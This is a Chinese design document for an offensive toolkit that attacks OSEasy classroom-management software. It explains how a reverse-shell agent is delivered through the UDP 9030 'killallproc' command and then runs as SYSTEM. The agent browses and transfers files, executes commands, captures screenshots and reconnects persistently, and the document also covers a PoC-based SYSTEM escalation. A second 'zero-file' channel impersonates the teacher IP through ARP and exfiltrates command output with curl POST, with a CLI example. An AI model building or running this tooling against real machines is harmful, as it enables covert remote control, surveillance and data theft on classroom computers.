# 远程 Agent 实现

远程控制页通过 9030 投放目标端 Agent，建立反向 TCP 会话，提供文件浏览、命令终端、截图、桌面预览和多目标管理。代码分为共享投放通道、监听与脚本分发、行协议客户端、页面编排四个部分。

## 界面截图

![远程控制概览](/assets/images/screenshot-agent.png)

*远程控制概览。*

![文件浏览](/assets/images/screenshot-agent-files.png)

*文件浏览。*

![命令终端与会话日志](/assets/images/screenshot-agent-log.png)

*命令终端与会话日志。*

![多目标工作区](/assets/images/screenshot-agent-multi.png)

*多目标工作区。*


## 1. 代码入口

| 层次 | 模块 | 职责 |
| --- | --- | --- |
| 页面 | `oseasy_toolkit/app/gui/pages/remote/tab.py` | 远程控制页、工具箱 CLI 执行框 |
| 面板 | `oseasy_toolkit/app/gui/pages/mmpc9030/agent/` | 目标列表、投放表单、单目标工作区、文件/终端/截图子页 |
| 共享通道 | `oseasy_toolkit/features/agent/hub.py` | 一个脚本 HTTP 服务 + 一个反连监听，供全部目标共用 |
| 监听 | `oseasy_toolkit/features/agent/listener.py`、`script_server.py` | 接受 Agent 回连、解析首个握手、分发脚本 |
| 目标脚本 | `features/agent/templates.py`、`templates_py.py` | PowerShell 与 Python 两套目标端实现 |
| 客户端 | `oseasy_toolkit/features/agent/client.py` | 行协议、文件分块、截图、命令执行 |
| 投放 | `features/udp/mmpc9030.py`、`features/agent/session.py` | 9030 `killallproc` 投放、单目标会话生命周期 |
| 诊断 | `features/agent/probe.py` | 探测目标机 Python 环境并回传结论 |
| 提权 | `features/agent/elevate.py` | 上传外部 PoC、执行、回读并判定 SYSTEM |

## 2. 投放链路

1. 本机启动脚本 HTTP 服务与反连 TCP 监听。GUI 使用 `AgentHub`，全部目标共享同一组端口；CLI 使用 `AgentSession`，一次投放一个会话。
2. 生成目标端启动命令行：从本机 HTTP 下载 `agent.ps1` 或 `agent.py` 并执行。
3. 通过 UDP 9030 向目标发送 `killallproc`，`cmd3` 为上述启动命令行。MMPC 将 `cmd3` 写入 `kill3.bat` 并以 SYSTEM 执行。
4. 目标脚本主动连接本机反连端口，发送 `HELLO` 握手；监听侧解析主机名、会话 ID 与通道令牌，再交给对应目标工作区。
5. 工作区建立后，文件、终端和截图操作均通过同一条行协议连接完成。

### 共享通道与重连

目标脚本把回连地址和端口写在内存中。为保证工具箱重启后脚本能继续重连，GUI 不按目标随机端口，而是使用固定的共享监听；`/agent.ps1` 与 `/agent.py` 始终同时分发，切换目标端模式不需要重启服务。

异常断线后，脚本按内置间隔重连原地址；主动断开时服务端发送 `BYE`，脚本回 `BYEOK` 后退出并清理自身文件。共享通道握手包含随机令牌，避免仅凭主机名顶替会话。

### 目标端模式

| 模式 | 启动方式 | 适用场景 | 主要限制 |
| --- | --- | --- | --- |
| PowerShell | 下载 `agent.ps1` 后执行 | 默认、兼容性好 | 依赖 PowerShell 执行策略与系统允许 |
| Python | 下载 `agent.py` 后用指定解释器执行 | 避开 PowerShell 特征 | 需要目标机有 Python，SYSTEM 会话还需要绝对路径 |

Python 模式按 `auto`、`python`、`py -3`、`python3` 的顺序尝试；默认不自动回退 PowerShell，避免重新引入 PowerShell 进程。

## 3. Agent 行协议

协议为 ASCII 行协议，行尾 `\n`。二进制和大文本用「首行长 + base64 分块」传输，结束行以 `E` 结尾。

| 类别 | 指令/应答 | 说明 |
| --- | --- | --- |
| 握手 | `HELLO`、`HELLO3`、`HELLO4` | 主机名、会话 ID、协议版本、通道令牌 |
| 信息 | `INFO`、`PWD`、`DRIVES`、`STAT`、`LS` | 主机身份、当前目录、可用磁盘根、文件属性、目录列表 |
| 文件 | `GETB`、`PUTB`、`MKDIR`、`REN`、`CP`、`RM` | 下载/上传与目录操作 |
| 截图 | `SHOT` | PNG 以 `SHOTB`、base64 分块、`SHOTE` 返回 |
| 命令 | `EXEC` | `cmd.exe /c` 执行并回传 stdout/stderr |
| 会话 | `PING`、`VER`、`BYE`、`DONE` | 存活、版本、主动结束 |

协议常量集中在 `features/agent/protocol.py`；PowerShell、Python 与母机客户端三处实现由 `tests/cases/agent_contract.py` 对照，避免指令漂移。

`DRIVES` 自协议版本 4 起提供，应答为 `DRIVES <base64>`，内容是以 `|` 分隔的盘符根（如 `C:\|D:\`）；PowerShell 版用 `[IO.DriveInfo]::GetDrives()` 只列就绪磁盘，Python 版逐个探测盘符（非 Windows 回退为文件系统根）。客户端按握手版本门控该命令：老版本 Agent（协议版本低于 4）不会收到 `DRIVES`，文件浏览退回当前目录所在盘，原有 `LS`/`PWD` 行为不受影响。

## 4. 工作区与界面

远程控制页为每个目标建立独立的 `TargetView`，包含：

- 概览：主机名、身份、会话 ID、系统、当前目录和上线时间。
- 文件浏览：最上级是「此电脑」虚拟根，列出目标机可用磁盘（C:、D: 等）；双击或回车进入盘根，盘根按「↑ 上一层」回到「此电脑」。在「此电脑」下不能执行上传、下载、删除、新建、重命名、复制等文件操作，会提示先进入具体磁盘。进入磁盘后提供目录列表、上传、下载、新建目录、重命名、删除、复制。
- 命令终端：可新建多个终端页签，输出写入会话日志。
- 桌面预览：按可调间隔执行 `SHOT`，优先用 ffmpeg 缩放显示，可保存当前帧 PNG。
- 会话日志与传输进度：每个目标独立，切换目标不中断连接。

远端的文件与命令任务在后台线程执行；截图轮询使用定时任务，目标断开或页面关闭时停止。目标列表显示连接状态、端口和上线时间，批量连接从扫描对话框选择目标。

顶部的「执行方」可以选择本机或远端。远程控制页底部的 CLI 执行框会把输入的命令行交给当前执行方，在远端运行同一份工具箱 CLI，并回显退出码、耗时与输出。

## 5. 权限提升

`elevate.py` 通过 Agent 已有的 `PUTB`、`EXEC`、`GETB` 完成 SYSTEM 执行流程：上传外部 PoC，执行 `--cmd`，读回输出并检查 `nt authority\system`。仓库不内置 PoC，默认只从 `OSEASY_POC_FASTPROX`、`tools/payloads/`、当前目录查找。没有 PoC 时功能明确失败，不下载或生成利用程序。

界面中的「提权自检」只读取身份和系统信息；「SYSTEM 执行」需要本地存在 PoC 并明确确认。使用前应确认目标系统版本、补丁状态以及该 PoC 的适用范围。

## 6. 9003 零文件命令通道

除 Agent 外，`features/proto9003/zero_file.py` 实现经教师端 9003 `cmd 0x0D` 下发命令的路径。

### 协议链

学生端分派器 `FUN_10076160` 把 `cmd 0x0D` 载荷交给 `Student.exe`，再由 `systemoper.dll` 按 JSON 的 `Path` 分派：`Path` 含 `cmd.exe` 时调用 `SYS_RunCommand(Para, Tag)`，执行 `cmd.exe /k <Para>`；否则调用 `SYS_RunProcess(Path, Para)`。帧载荷是原始 UTF-8 JSON，`f3` 取载荷长度。

### 回传方式

| 模式 | 命令形态 | 特点 |
| --- | --- | --- |
| `http` | 命令输出经系统自带 `curl.exe` 以 POST 发给本机 `ExfilServer` | 使用签名的系统组件，输出实时可见 |
| `smb` | 把输出重定向到可访问共享的文件 | 不依赖 HTTP，但需要共享权限 |
| `none` | 只执行，不回传 | 盲执行，流量最少 |

`ZeroFileOperator` 组合 `TeacherServer` 与 `ExfilServer`：先建立伪教师会话，再向目标学生发送 `0x0D`，可接收多条命令并按 `linger` 等待回传。命令行入口为 `zero`：

```bash
python3 -m oseasy_toolkit zero --listen 0.0.0.0:9003 \
    --cmd "whoami /priv" --exfil http \
    --http-bind 0.0.0.0:8080 --linger 30 --out zero_file_out
```

### 前提与验证

该路径必须先占据学生配置的教师 IP（ARP、IP 别名或配置修改），执行身份为学生登录用户或管理员（取决于 Student.exe 的启动身份），不会自动持久化。实机验证 run `43262710796` 在模拟学生上通过：三条命令均返回 rc=0，HTTP 回传包含 `whoami`、主机名与 Windows 版本，且未产生 `kill3.bat`。该验证使用教师端与模拟学生的闭环，不代表任意学生机都已验证。

### 与 Agent 的分工

Agent 通过 9030 `killallproc` 投放，默认获得 SYSTEM 通道，可持久化、交互式执行并提供文件与截图能力；零文件通道依赖教师会话，不落盘、无需 PowerShell，但需要占据教师 IP，适合作为研究和单次命令验证路径。当前桌面入口没有零文件发送表单，相关能力通过命令行 `zero` 使用。

## 7. 验证与限制

- `tests/cases/agent*.py` 覆盖部署、文件传输、会话生命周期、重连和协议契约；`tests/gui/agent_*.py` 覆盖多目标界面与操作。
- Agent 使用明文 TCP/HTTP，没有传输加密；目标端脚本依赖系统允许 PowerShell 或存在 Python。
- 9030 投放需要目标 MMPC 服务运行且 9030 可达；UDP 发送成功不代表目标执行成功，需等待回连或使用探测结果判断。
- 会话日志、截图与文件只保存在本机，退出时不会自动删除目标上的 `kill3.bat` 或 PoC 文件。
- Agent 的 SYSTEM 身份由 9030 `killallproc` 的父进程决定；普通用户权限投放与 SYSTEM 权限投放的能力边界不同。

## 8. 相关文档

- [9030 命令页实现](mmpc9030.md)
- [伪教师端实现](fake-teacher.md)
- [9030 反向连接链](../../oseasy/reports/mmpc/02_9030_RCE_REVERSHELL.md)
- [远程命令链分析](../../oseasy/reports/remotecommand/00_OVERVIEW.md)
